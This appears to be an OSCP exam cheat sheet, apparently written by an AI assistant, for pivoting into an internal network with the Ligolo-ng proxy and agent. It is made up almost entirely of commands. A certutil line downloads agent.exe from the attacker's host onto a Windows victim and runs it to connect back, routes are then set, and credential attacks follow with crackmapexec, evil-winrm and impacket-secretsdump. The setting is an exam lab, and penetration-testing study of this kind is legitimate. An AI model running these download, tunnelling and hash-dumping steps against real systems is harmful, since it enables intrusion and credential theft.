
---

Verify:

```bash
file proxy
```

Must say: `ARM aarch64`

---

## 🔹 STEP 1 — Start proxy (ATTACKER)

```bash
./proxy -selfcert
```

Expected:

```
Listening on 0.0.0.0:11601
```

Leave running.

---

## 🔹 STEP 2 — Create tunnel interface (ONCE PER BOOT)

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

Verify:

```bash
ip a | grep ligolo
```

---

## 🔹 STEP 3 — Enable forwarding (CRITICAL FOR ARM)

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

🔥 Without this → traffic silently dies in exam.

---

## 🔹 STEP 4 — Send agent to victim

On Kali:

```bash
python3 -m http.server 8000
```

On Windows victim:

```powershell
certutil -urlcache -f http://<KALI_IP>:8000/agent.exe agent.exe
agent.exe -connect <KALI_IP>:11601 -ignore-cert
```

---

## 🔹 STEP 5 — Attach session + route (AUTOMATIC FIRST)

Inside proxy console:

```
session
select 1
autoroute
```

If it prints:

```
[+] Route added: 10.10.120.0/24
```

→ GOOD, skip manual route.

---

## 🔹 STEP 6 — MANUAL ROUTE (THIS IS WHAT YOU SHOWED 🔥)

If autoroute FAILS or doesn’t add subnet:

### First list victim interfaces:

```
ifconfig
```

Note subnet (example: `10.10.120.0/24`)

### Then on ATTACKER:

```bash
sudo ip route add 10.10.120.0/24 dev ligolo
```

🔥 This line is **100% exam-relevant**  
🔥 This is what fixes broken autoroute

Verify:

```bash
ip route | grep ligolo
```

You must see:

```
10.10.120.0/24 dev ligolo
```

---

## 🔹 STEP 7 — TEST PIVOT (CONFIRM WORKING)

```bash
ping 10.10.120.5
```

Scan (ARM safe):

```bash
nmap -sT -Pn 10.10.120.0/24
```

⚠️ ALWAYS:

- `-sT`
    
- `-Pn`
    

Never:

- `-sS`
    
- Masscan
    
- SYN scans
    

---

## 🔹 STEP 8 — AD ATTACKS WORK NORMALLY NOW

Examples:

```bash
crackmapexec smb 10.10.120.0/24
evil-winrm -i 10.10.120.5 -u user -p pass
impacket-secretsdump DOMAIN/user@10.10.120.5
```

No proxychains.  
No socks.  
Transparent routing.

---

# 🔥 OSCP EXAM EMERGENCY FIXES (MEMORIZE)

### ❌ No traffic flows

```bash
sudo sysctl -w net.ipv4.ip_forward=1
sudo ip route add 10.10.120.0/24 dev ligolo
```

---

### ❌ Autoroute adds wrong subnet

Inside proxy:

```
ifconfig
autoroute 10.10.120.0/24
```

OR manually:

```bash
sudo ip route add 10.10.120.0/24 dev ligolo
```

---

### ❌ Ping works, nmap fails

Always:

```bash
nmap -sT -Pn
```

---

### ❌ Agent disconnected

On victim:

```powershell
agent.exe -connect <KALI_IP>:11601 -ignore-cert
```

---

# ⭐ FINAL EXAM FLOW (THIS IS GOLD)

This is the **exact muscle memory** you’ll use tomorrow:

### ATTACKER

```bash
./proxy -selfcert
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo sysctl -w net.ipv4.ip_forward=1
```

### VICTIM

```powershell
agent.exe -connect <IP>:11601 -ignore-cert
```

### PROXY

```
session
select 1
autoroute
```

### IF NEEDED (manual fix 🔥)

```bash
sudo ip route add 10.10.120.0/24 dev ligolo
```

### TEST

```bash
ping 10.10.120.5
nmap -sT -Pn 10.10.120.0/24
```

---
